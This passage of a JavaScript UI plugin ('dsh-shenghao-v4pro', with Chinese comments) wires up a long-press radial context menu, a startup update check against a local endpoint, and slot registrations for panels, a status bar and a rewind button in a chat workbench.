        e.preventDefault();  // 阻止系统右键菜单
      }, true);

      // 右键按下：记录时间 + 坐标，启动长按计时
      document.addEventListener("mousedown", function (e) {
        if (e.button !== 2) return;
        var s = shLoadSettings();
        if (s.contextMenu === false) return;
        if (e.shiftKey) return;
        if (shIsEditableTarget(e.target)) return;
        var st = shRadialState;
        st.pressed = true;
        st.px = e.clientX;
        st.py = e.clientY;
        st.downAt = Date.now();
        if (st.pressTimer) clearTimeout(st.pressTimer);
        st.pressTimer = setTimeout(function () {
          if (!st.pressed) return;   // 已松开，不弹
          shRadialShow(st.px, st.py);
        }, SH_RADIAL_LONG_PRESS);
      }, true);

      // 鼠标移动 → 高亮扇区实时跟随指针方向（纯角度，指哪高亮哪）
      document.addEventListener("mousemove", function (e) {
        if (!shRadialState.active) return;
        var st = shRadialState;
        var idx = shRadialHit(e.clientX, e.clientY);
        if (idx !== st.over) {
          st.over = idx;
          shRadialRender(idx >= 0 ? idx : -1);
        }
      }, true);

      // 右键松开 → 圆盘消失 + 触发当前高亮扇区（短按则只清计时，什么都不做）
      document.addEventListener("mouseup", function (e) {
        if (e.button !== 2) return;
        var st = shRadialState;
        if (st.active) {
          shRadialCommit(e.clientX, e.clientY);
        } else {
          st.pressed = false;
          if (st.pressTimer) { clearTimeout(st.pressTimer); st.pressTimer = null; }
        }
      }, true);

      // 左键 / 滚轮 / Esc → 取消圆盘
      document.addEventListener("mousedown", function (e) {
        if (e.button === 2) return;
        if (shRadialState.active) shRadialClose();
      }, true);
      document.addEventListener("keydown", function (e) {
        if (e.key === "Escape" && shRadialState.active) shRadialClose();
      }, true);
    }

    function mountShenghaoAdvancedUI(ctx) {
      if (mountShenghaoAdvancedUI._on) return;
      mountShenghaoAdvancedUI._on = true;
      shCtx = ctx || null;
      shEnsureBaseCss();
      shDetectHostTheme();
      shBindShortcuts();
      shBindContextMenu();
      shWatchArmorStatus();
      shWatchCatalogUpdates();
      shApplySidebar();
      shCheckUpdateOnStartup();
    }

    // ---- 启动时自动检查插件更新（延迟 3s，避免阻塞启动；有新版弹通知）----
    function shCheckUpdateOnStartup() {
      if (shCheckUpdateOnStartup._done) return;
      shCheckUpdateOnStartup._done = true;
      var s = shLoadSettings();
      if (s.autoUpdate === false) return; // 设置里可关
      setTimeout(function () {
        fetchJson("/shenghao/update-check?t=" + Date.now(), { headers: { "Accept": "application/json" } })
          .then(function (d) {
            if (d && d.updateAvailable && d.latest) {
              shNotify("生蚝工作台有新版本 v" + d.latest + "（当前 v" + d.current + "），可打开工作台检查更新", "warn", 8000);
              shLog("检查更新", d.current + " → " + d.latest);
            }
          })
          .catch(function () { /* 静默失败，不打扰 */ });
      }, 3000);
    }

    // =====================================================================
    // Slot 注册（保持原有全部 5 个契约 slot，状态栏合并为单个 UnifiedStatusBar）
    // =====================================================================
    try {
      var injectPanellist = function (ctx) {
        ctx.slots.inject("sidebar.panellist", function () {
          return ctx.slots.register(
            { name: "sidebar.panellist", id: PANEL_ID, order: 55, label: function () { return TAB_LABEL; } },
            function () {
              return h("svg", { width: 16, height: 16, viewBox: "0 0 24 24", fill: "none", stroke: "currentColor", strokeWidth: 2, strokeLinecap: "round", strokeLinejoin: "round" },
                h("path", { d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z" }),
                h("path", { d: "m9 12 2 2 4-4" })
              );
            }
          );
        });
      };
    } catch (e) {}

    try {
      var injectMain = function (ctx) {
        ctx.slots.inject("main", function () {
          return ctx.slots.register({ name: "main", key: PANEL_ID }, function (props) {
            return h(WorkbenchPanel, props);
          });
        });
      };
    } catch (e) {}

    try {
      var injectDock = function (ctx) {
        ctx.slots.inject("conversation.input.dock", function () {
          return ctx.slots.register(
            { name: "conversation.input.dock", id: "shenghao-v4pro-dock", order: 50 },
            ArmorBadge
          );
        });
      };
    } catch (e) {}

    function apply(ctx) {
      try { injectPanellist(ctx); } catch (e) {}
      try { injectMain(ctx); } catch (e) {}
      try { injectDock(ctx); } catch (e) {}
      try { mountToolRailDom(); } catch (e) { console.error("[shenghao-v4pro] 工具栏注入失败:", e); }
      try { mountShenghaoAdvancedUI(ctx); } catch (e) { console.error("[shenghao-v4pro] 高级界面功能注入失败:", e); }
      // 单行统一状态栏（shell.bottom）
      try {
        ctx.slots.inject("shell.bottom", function () {
          return ctx.slots.register({ name: "shell.bottom" }, function () {
            return h(UnifiedStatusBar, {
              onJump: function () {
                statusTabBus.emit();
                try { if (ctx.layout && typeof ctx.layout.selectPanel === "function") ctx.layout.selectPanel(PANEL_ID); } catch (e) {}
              }
            });
          });
        });
      } catch (e) {}
      try {
        ctx.slots.inject("conversation.chat.assistant-actions", function () {
          return ctx.slots.register({
            name: "conversation.chat.assistant-actions",
            id: "shenghao-rewind",
            order: 90,
            inject: function (sessionId) { return { sessionId: sessionId }; }
          }, RewindActionButton);
        });
      } catch (e) {}
    }

    exports.name = "dsh-shenghao-v4pro";
    exports.inject = inject;
    exports.apply = apply;
    return module.exports;
  }
});
